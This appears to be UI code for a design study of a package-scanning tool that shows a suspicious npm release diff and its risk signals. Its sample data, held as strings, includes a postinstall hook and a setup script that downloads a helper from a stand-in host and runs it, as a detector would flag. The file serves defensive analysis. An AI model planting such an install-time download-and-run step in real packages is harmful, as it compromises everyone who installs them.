
// Illustrative data shared by the two local design studies.
const files = [
  {
    name:'setup.js', risk:'Suspicious', note:'External download',
    title:'setup.js replaces a bundled helper with a download', loc:'20–23',
    traits:[['Suspicious','Downloads an executable',21],['Notable','New host',21,'bins.example']],
    rows:[
      [20,20,'async function setup() {'],
      [21,21,'  const tool = bundled("png")','  const tool = await fetchTool("https://bins.example/png")'],
      [22,22,'  await run(tool)'], [23,23,'}']
    ]
  },
  {
    name:'package.json', risk:'Suspicious', note:'Install hook',
    title:'npm now runs setup.js on install', loc:'8–11',
    traits:[['Suspicious','Runs code at install time',9],['Notable','New lifecycle hook',9,'postinstall']],
    rows:[
      [8,8,'  "scripts": {'], [0,9,'','    "postinstall": "node setup.js",'],
      [9,10,'    "test": "node test.js"'],[10,11,'  },']
    ]
  },
  {
    name:'lib/png.js', risk:'', note:'Padding fix',
    title:'Negative padding is clamped to zero', loc:'42–47', traits:[],
    rows:[
      [42,42,'function pad(bytes, width) {'],
      [43,43,'  const size = width - bytes.length','  const size = Math.max(0, width - bytes.length)'],
      [0,44,'','  if (size === 0) {'],[0,45,'','    return bytes'],[0,46,'','  }'],
      [44,47,'  return append(bytes, size)']
    ]
  }
]
const metrics = [
  ['Download hosts','setup.js','0','1','New'],
  ['Install hooks','package.json','0','1','New'],
  ['External URLs','setup.js','1','2','↑ 100%'],
  ['Await expressions','setup.js','4','5','↑ 25%'],
  ['Function calls','lib/png.js','7','8','↑ 14.3%'],
  ['String literals','package.json','25','27','↑ 8%'],
  ['Local calls','setup.js','18','17','↓ 5.6%'],
  ['Source lines','lib/png.js','84','87','↑ 3.6%'],
  ['Archive size','Package','96 KiB','97 KiB','↑ 1.0%'],
  ['Source lines','Package','8,412','8,416','↑ 0.05%']
]
const changes = [
  ['Imported symbols', [['fetchTool',0,21],['Math.max',2,43],['bundled',0,21,true]]],
  ['String literals', [['https://bins.example/png',0,21],['postinstall',1,9],['node setup.js',1,9],['png',0,21,true]]]
]
const A = document.body.classList.contains('evidence')
const sha='a9805babb65e1d43d29735d061402211641725876dc12221e712abd8807d0372'
const app = document.querySelector('#app')
const icon = d => `<svg aria-hidden="true" viewBox="0 0 20 20" width="16" height="16" stroke="currentColor" stroke-width="1.6" stroke-linecap="round" stroke-linejoin="round" fill="none"><path d="${d}"/></svg>`
const copy = icon('M7 7h10v11H7zM4 14H2V2h10v2')
const arrow = icon('M3 10h14m-5-5 5 5-5 5')
const down = icon('m5 8 5 5 5-5')
const versions = `<span class="pair">4.8.2 ${arrow} <b>4.8.3</b></span><span class="patch">Patch</span>`
const dot = risk => `<span class="dot ${risk}" title="${risk||'No new traits'}" role="img" aria-label="${risk||'No new traits'}"></span>`
const judges = [['H','Heuristics','Benign'],['M','Machine learning','Benign'],['L','LLM','No judgment'],['D','Drift heuristics','Suspicious'],['DL','Drift LLM','Suspicious']]
function identity(evidence) {
  return `<div class="identity">
    <div class="meta"><span class="verdict">Suspicious</span><div class="judges">${judges.map(([abbr,name,risk])=>`<span tabindex="0" class="${risk}" aria-label="${name} · ${risk}" data-tip="${name} · ${risk}">${abbr}</span>`).join('')}</div><span class="credit">Powered by <b>Atomdrift Scan</b></span></div>
    <h1>pixel-mill <span>4.8.3</span></h1>
    <div class="id"><span>SHA-256</span><code>${sha}</code><button id="copy" aria-label="Copy SHA-256" title="Copy SHA-256">${copy}</button></div>
    <nav aria-label="Analysis views"><button data-view="file" ${evidence?'aria-current="page"':''}>Evidence</button><button data-view="drift" ${!evidence?'aria-current="page"':''}>Drift</button></nav>
  </div>`
}
const summary = `<div class="assessment">
  <div class="mobile-release">${versions}<small>3 of 48 files changed</small></div><h2>Installation now runs a downloaded helper</h2>
  <div class="reason"><b>Heuristics</b><span><strong>Unusual for a patch</strong> · First install hook and first external download.</span></div>
  <div class="reason"><b>LLM</b><span>The release notes mention a PNG padding fix but omit the new install step.</span></div>
</div>`
function syntax(source) {
  return source.split(/("[^"]*"|\b(?:async|await|function|const|return|if)\b|\b\w+(?=\())/g).map((s,i)=> i%2 ? `<span class="${s.startsWith('"')?'str':source.includes(s+'(')?'fn':'kw'}">${s}</span>` : s).join('')
}
function line(old,now,text,type='',single=false) {
  const sign = type==='del'?'−':type==='add'?'+':''
  return `<div class="line ${type} ${single?'single':''}"><span>${old||''}</span>${single?'':`<span>${now||''}</span>`}<i>${sign}</i><code>${syntax(text)}</code></div>`
}
function diff(f,split=false,onlyNew=false) {
  const unified = f.rows.map(([o,n,b,a])=>onlyNew?line(n,0,a||b,a?'hit':'',true):a?(o?line(o,0,b,'del'):'')+line(0,n,a,'add'):line(o,n,b)).join('')
  const paired = split?`<div class="paired"><div class="colhead">4.8.2 <span>Before</span></div><div class="colhead">4.8.3 <span>After</span></div>
    ${f.rows.map(([o,n,b,a])=>line(o,0,b,!o?'empty':a?'del':'',true)+line(n,0,a||b,a?'add':'',true)).join('')}</div>`:''
  return `<div class="code ${split?'split':''}">${paired}<div class="unified">${unified}</div></div>`
}
function traits(f,open=false) {
  return f.traits.length ? `<details class="traits" ${open?'open':''}><summary>${down}${f.traits.length} added traits</summary>
    ${f.traits.map(([risk,label,n,value])=>`<div class="trait"><span class="${risk}">${dot(risk)}${risk}</span> <span>${label}${value?` <code>${value}</code>`:''}</span><small>Line ${n}</small></div>`).join('')}</details>`:''
}
function region(f,i,onlyNew=false) {
  return `<details id="f${i}" class="region" ${i<2?'open':''}><summary>${dot(f.risk)}<b>${onlyNew?f.traits[0][1]:f.title}</b><span class="loc">${f.name} · ${f.loc}</span>${down}</summary>
    ${diff(f,false,onlyNew)}${onlyNew?'':traits(f)}</details>`
}
function filesNav(selected) {
  return files.map((f,i)=>`<button data-file="${i}" ${selected===i?'aria-current="true"':''}>
    ${dot(f.risk)}<span><code>${f.name}</code>${A?'':`<small>${f.note}</small>`}</span>
    <span class="count"><em>+${f.rows.filter(r=>r[3]).length}</em><i>−${f.rows.filter(r=>r[0]&&r[3]).length}</i></span></button>`).join('')
}
function detailTable() {
  return `<div id="metrics"><h3>Changed metrics<span>10 largest changes</span></h3><table>
    <thead><tr><th>Metric</th><th>Scope</th><th>4.8.2</th><th>4.8.3</th><th>Change</th></tr></thead>
    <tbody>${metrics.map(([name,scope,o,n,delta])=>`<tr><td>${name}<small>${scope}</small></td><td>${scope}</td><td>${o}</td><td>${n}</td><td class="${delta.startsWith('↓')?'red':'green'}">${delta}</td></tr>`).join('')}</tbody></table></div>`
}
function samples() {
  return `<div class="samples">${changes.map(([name,entries],j)=>`<section id="s${j}"><h3>${name}<span class="count"><em>+${entries.filter(e=>!e[3]).length}</em><i>−1</i></span></h3>
    ${entries.map(([v,i,n,removed])=>`<button data-file="${i}" data-line="${n}" data-side="${removed?"del":"add"}"><b class="${removed?'red':'green'}">${removed?'−':'+'}</b><code>${v}</code><small>${files[i].name} · ${n}</small></button>`).join('')}</section>`).join('')}</div>`
}
function rail() {
  return `<aside>
    <section><h3>Release</h3><div class="release">${versions}</div>
      <div class="kv">Registry <code>npm</code></div><div class="kv">File <code>pixel-mill-4.8.3.tgz</code></div>
    </section>
    <section><h3>Changed files<span>3 of 48</span></h3><div class="files">${filesNav()}</div></section>
    <section><h3>Other changes</h3>${[['s0','Imported symbols','+2  −1'],['s1','String literals','+3  −1'],['metrics','Changed metrics','10']].map(([id,name,n])=>`<a href="#${id}">${name}<span>${n}</span>${arrow}</a>`).join('')}</section>
  </aside>`
}
function review() {
  return `<div class="layout"><article>${identity(false)}${summary}
    <h3>Changes by risk<button id="expand">Show all traits</button></h3>
    ${files.map((f,i)=>region(f,i)).join('')}${samples()}${detailTable()}
    </article>${rail()}</div>`
}
let active=0, split=true
function inspector() {
  const f=files[active]
  return `<div class="browser" id="browser">
    <div class="chooser"><h3>Changed files<span>3 of 48</span></h3><div class="files">${filesNav(active)}</div></div>
    <section class="inspect"><div class="bar"><h3>${dot(f.risk)}${f.title}</h3>
      <div class="toggle"><button data-mode="unified" aria-pressed="${!split}">Unified</button><button data-mode="split" aria-pressed="${split}">Split</button></div></div>
      ${diff(f,split)}${traits(f,true)}
    </section></div>`
}
function compare() {
  return `${identity(false)}<div class="intro"><div class="version">${versions}</div>${summary}</div>
    ${inspector()}<div class="extras">${detailTable()}${samples()}</div>`
}
function highlight(target,button){
  const {line,side}=button.dataset
  if(!line)return
  for(const row of target.querySelectorAll('.line.'+side)){
    if([...row.querySelectorAll(':scope > span')].some(n=>n.textContent===line)){
      row.classList.remove('flash')
      void row.offsetWidth
      row.classList.add('flash')
    }
  }
}
function render(file=false) {
  app.innerHTML = file?`<article class="current">${identity(true)}<h3>Evidence<span>pixel-mill-4.8.3.tgz</span></h3>${files.slice(0,2).map((f,i)=>region(f,i,true)).join('')}</article>`:A?review():compare()
}
render()
app.addEventListener('click',async e=>{
  const button=e.target.closest('button')
  if(!button)return
  const {view,file,mode}=button.dataset
  if(view){
    render(view==='file')
    app.querySelector('[aria-current="page"]').focus({preventScroll:true})
  } else if(button.id==='copy'){
    try {await navigator.clipboard.writeText(sha); button.textContent='Copied'}
    catch {window.getSelection().selectAllChildren(button.previousElementSibling);button.textContent='Selected'}
    setTimeout(()=>button.innerHTML=copy,1400)
  } else if(button.id==='expand'){
    const open=button.textContent==='Show all traits'
    app.querySelectorAll('.traits').forEach(d=>{d.open=open;if(open)d.closest('.region').open=true})
    button.textContent=open?'Hide all traits':'Show all traits'
  } else if(A&&file!=null){
    const target=document.querySelector('#f'+file)
    target.open=true
    highlight(target,button)
    target.scrollIntoView({block:'center'})
    target.querySelector('summary').focus({preventScroll:true})
  } else if(!A&&(mode||file!=null)){
    if(mode)split=mode==='split'
    if(file!=null)active=Number(file)
    const jump=button.closest('.samples')
    app.querySelector('.browser').outerHTML=inspector()
    const target=app.querySelector('.browser')
    target.querySelector(mode?'[aria-pressed=true]':'[aria-current]').focus({preventScroll:true})
    highlight(target,button)
    if(jump)target.scrollIntoView({block:'center'})
  }
})

